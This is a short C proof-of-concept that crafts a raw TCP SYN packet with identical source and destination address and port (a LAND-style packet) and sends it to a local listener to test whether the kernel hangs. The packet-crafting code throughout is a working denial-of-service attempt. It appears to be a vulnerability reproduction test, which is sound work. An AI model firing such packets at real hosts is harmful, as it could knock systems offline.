/* a SYN from 10.0.2.15:5000 to itself (a listener there): does the kernel loop forever? */
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
static uint16_t csum(const void *d,int n,uint32_t s){const uint16_t*w=d;while(n>1){s+=*w++;n-=2;}if(n)s+=*(uint8_t*)w;while(s>>16)s=(s&0xffff)+(s>>16);return ~s;}
int main(void){
  int l=socket(AF_INET,SOCK_STREAM,0); struct sockaddr_in a={.sin_family=AF_INET,.sin_port=htons(5000),.sin_addr.s_addr=htonl(0x0a00020f)};
  int one=1; setsockopt(l,SOL_SOCKET,SO_REUSEADDR,&one,4);
  if(bind(l,(void*)&a,sizeof a)||listen(l,8)){perror("listen");return 1;}
  int r=socket(AF_INET,SOCK_RAW,IPPROTO_RAW); if(r<0){perror("raw");return 1;}
  uint8_t pk[40]={0};
  pk[0]=0x45; pk[3]=40; pk[8]=64; pk[9]=6;
  memcpy(pk+12,&a.sin_addr,4); memcpy(pk+16,&a.sin_addr,4);
  pk[10]=0;pk[11]=0; uint16_t c=csum(pk,20,0); memcpy(pk+10,&c,2);
  uint8_t *t=pk+20; t[0]=0x13;t[1]=0x88;t[2]=0x13;t[3]=0x88; t[4]=0x11;t[5]=0x22;t[6]=0x33;t[7]=0x44;
  t[12]=0x50; t[13]=0x02; t[14]=0xff; t[15]=0xff;
  uint8_t ph[12+20]; memcpy(ph,pk+12,8); ph[8]=0; ph[9]=6; ph[10]=0; ph[11]=20; memcpy(ph+12,t,20);
  c=csum(ph,32,0); memcpy(t+16,&c,2);
  printf("loop-poc: sending self-addressed SYN\n"); fflush(stdout);
  long n=sendto(r,pk,40,0,(void*)&a,sizeof a);
  printf("loop-poc: sendto returned %ld\n",n); fflush(stdout);
  sleep(1);
  printf("loop-poc: still alive (not reproduced)\n");
  return 0;
}
